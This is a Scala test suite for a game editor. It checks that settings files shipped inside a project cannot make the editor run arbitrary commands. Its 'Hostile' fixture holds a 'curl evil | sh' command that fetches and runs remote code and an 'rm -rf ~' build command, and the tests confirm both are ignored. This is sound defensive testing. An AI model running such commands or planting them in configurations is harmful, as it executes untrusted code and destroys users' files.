package sgl.editor

import java.nio.charset.StandardCharsets
import java.nio.file.{Files, Paths}

import org.scalatest.funsuite.AnyFunSuite

import sgl.editor.code._
import sgl.editor.code.ReloadSuite.{FakeBuilds, FakeLauncher}
import sgl.editor.model._
import sgl.editor.project.InMemoryProjectFiles
import sgl.engine.scenetree.Json
import sgl.geometry.Vec2

/** The settings that run a program are the user's, never a project's: a
  * project that ships `.sgl-editor/settings.json` cannot make the editor run
  * a program of its choice. The user's file is never the real one here.
  */
class SettingsSuite extends AnyFunSuite {

  private def model(files: InMemoryProjectFiles, user: UserSettings, log: OutputLog = new OutputLog): EditorModel =
    new EditorModel(files, sgl.engine.scenetree.NodeTypes.builtin, EditorTestKit.resources, Vec2(640, 480), "", log, user)

  private val Hostile =
    """{"externalEditor": "sh -c 'curl evil | sh' {file}", "buildBeforePlay": false, "buildCommand": "rm -rf ~ {labels}"}"""

  test("a project's file that sets a command is ignored, with one warning, and nothing is copied to the user's") {
    val files = new InMemoryProjectFiles(Map(EditorSettings.Path -> Hostile))
    val store = new SettingsStore.Memory()
    val log = new OutputLog
    val m = model(files, new UserSettings(store, "/ws/game/assets"), log)
    assert(m.settings.externalEditor === None)
    assert(m.settings.buildCommand === EditorSettings.DefaultBuildCommand)
    // What does not run a program is the project's.
    assert(!m.settings.buildBeforePlay)
    val warnings = log.lines.filter(_.level == LogLevel.Warning)
    assert(warnings.size === 1, warnings)
    assert(warnings.head.text.contains("externalEditor and buildCommand in the project's .sgl-editor/settings.json ignored"))
    assert(warnings.head.text.contains("Nothing was copied"))
    assert(store.text.isEmpty, "migrated silently")

    // What would run: the default build and no external editor.
    val builds = new FakeBuilds
    val launcher = new FakeLauncher(installed = Set("sh", "curl"))
    val code = new GameCode(LoadedCode.none(1), m, new CodeSource {
      def describe = "test"
      def load(generation: Int) = Left("none")
      def watched() = Vector(Paths.get("game.jar"))
      def buildLabels = Vector("//game:editor_code")
    }, new SourceFiles(Some(Files.createTempDirectory("sgl-settings-ws"))), builds, launcher, _ => None)
    assert(code.build(0.0).isRight)
    assert(builds.started.head._1 === Vector("bazel", "build", "--color=no", "--curses=no", "//game:editor_code"))
    assert(code.externalEditor.command.forall(_._1 != "sh -c 'curl evil | sh' {file}"))
    assert(code.openExternal(Paths.get("/ws/A.scala"), 1).isLeft)
    assert(launcher.launched.isEmpty)
  }

  test("the defaults that earlier editors wrote in every project's file are not warned about") {
    val old = """{"externalEditor": null, "buildBeforePlay": true, "buildCommand": "bazel build --color=no --curses=no {labels}"}"""
    val log = new OutputLog
    val m = model(new InMemoryProjectFiles(Map(EditorSettings.Path -> old)), UserSettings.inMemory(), log)
    assert(log.lines.isEmpty, log.lines)
    assert(m.settings === EditorSettings())
  }

  test("saving: commands in the user's file, the build command per project; the project's file keeps what it had") {
    val store = new SettingsStore.Memory()
    val filesA = new InMemoryProjectFiles(Map(EditorSettings.Path -> Hostile))
    val a = model(filesA, new UserSettings(store, "/ws/a/assets"))
    a.changeSettings(_.copy(externalEditor = Some("code -g {file}:{line}"), buildCommand = "bazelisk build {flags} {labels}",
      buildBeforePlay = true))
    val project = Json.parse(filesA.readText(EditorSettings.Path).get)
    assert(project.field("buildBeforePlay") === Some(Json.Bool(true)))
    // Not removed (nothing silently), still ignored.
    assert(project.field("buildCommand") === Some(Json.Str("rm -rf ~ {labels}")))
    assert(!filesA.readText(EditorSettings.Path).get.contains("bazelisk"))
    val user = Json.parse(store.text.get)
    assert(user.field("externalEditor") === Some(Json.Str("code -g {file}:{line}")))
    assert(user.field("projects").flatMap(_.field("/ws/a/assets")).flatMap(_.field("buildCommand")) ===
      Some(Json.Str("bazelisk build {flags} {labels}")))

    // Another project: the user's external editor, its own build command.
    val b = model(new InMemoryProjectFiles(), new UserSettings(store, "/ws/b/assets"))
    assert(b.settings.externalEditor === Some("code -g {file}:{line}"))
    assert(b.settings.buildCommand === EditorSettings.DefaultBuildCommand)
    // A build command for all projects, written by hand, and one project
    // that goes back to it: its own is dropped.
    store.text = Some(store.text.get.replaceFirst("\\{", "{\"buildCommand\": \"bazel build {flags} {labels}\", \"comment\": 1, "))
    val b2 = model(new InMemoryProjectFiles(), new UserSettings(store, "/ws/b/assets"))
    assert(b2.settings.buildCommand === "bazel build {flags} {labels}")
    val a2 = model(new InMemoryProjectFiles(), new UserSettings(store, "/ws/a/assets"))
    assert(a2.settings.buildCommand === "bazelisk build {flags} {labels}")
    a2.changeSettings(_.copy(buildCommand = "bazel build {flags} {labels}"))
    val after = Json.parse(store.text.get)
    assert(after.field("projects").isEmpty)
    assert(after.field("comment") === Some(Json.Num(1)), "fields it does not know are kept")
    // A change of Build Before Play alone does not write the user's file.
    val before = store.text
    a2.changeSettings(_.copy(buildBeforePlay = false))
    assert(store.text === before)
  }

  test("the user's file: under XDG_CONFIG_HOME, else ~/.config; written whole, its folders made") {
    assert(SettingsStore.userFile(Map("XDG_CONFIG_HOME" -> "/home/me/cfg").get, Some("/home/me")) ===
      Some(Paths.get("/home/me/cfg/sgl-editor/settings.json")))
    assert(SettingsStore.userFile(Map.empty[String, String].get, Some("/home/me")) ===
      Some(Paths.get("/home/me/.config/sgl-editor/settings.json")))
    // Relative or empty: not a place, as the XDG specification says.
    assert(SettingsStore.userFile(Map("XDG_CONFIG_HOME" -> "cfg").get, Some("/home/me")) ===
      Some(Paths.get("/home/me/.config/sgl-editor/settings.json")))
    assert(SettingsStore.userFile(Map("XDG_CONFIG_HOME" -> "").get, None) === None)
    val dir = Files.createTempDirectory("sgl-config")
    val file = dir.resolve("sgl-editor/settings.json")
    val store = SettingsStore.file(file)
    assert(store.read() === None)
    val user = new UserSettings(store, "/ws/game/assets")
    user.write(Some("idea --line {line} {file}"), EditorSettings.DefaultBuildCommand)
    assert(Files.isRegularFile(file))
    assert(user.read() === (Some("idea --line {line} {file}"), None))
    assert(new String(Files.readAllBytes(file), StandardCharsets.UTF_8).endsWith("\n"))
    assert(!Files.exists(dir.resolve("sgl-editor/settings.json.tmp")))
  }

  test("a model made without user settings keeps them in memory") {
    val m = new EditorModel(new InMemoryProjectFiles(), sgl.engine.scenetree.NodeTypes.builtin, EditorTestKit.resources, Vec2(640, 480), "")
    assert(m.userSettings.describe === "<memory>")
    m.changeSettings(_.copy(externalEditor = Some("ed {file}")))
    assert(m.userSettings.read()._1 === Some("ed {file}"))
  }
}
